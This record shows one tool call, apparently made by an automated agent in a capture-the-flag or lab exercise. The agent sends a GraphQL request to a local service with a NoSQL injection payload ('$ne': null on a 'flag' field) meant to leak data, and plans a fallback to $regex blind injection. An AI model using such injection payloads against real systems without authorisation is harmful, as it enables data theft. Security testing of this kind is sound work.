# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s，若空则改用 $regex 盲注或 /api/domains 路径探测","directly_call_identifier":"nosql_inject_flag_field_probe","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"{\"query\":\"query { users(search: \\\"{\\\\\\\"flag\\\\\\\": {\\\\\\\"$ne\\\\\\\": null}}\\\", options: \\\"{\\\\\\\"skip\\\\\\\": 0, \\\\\\\"limit\\\\\\\": 10}\\\") { username email } }\"}","content-type":"application/json","https":"auto","method":"POST","redirect-times":3,"show-request":"no","timeout":10,"url":"http://127.0.0.1:5003/api/users"},"next_movements":[{"id":"probe_domain_endpoint","op":"doing"}]}
```

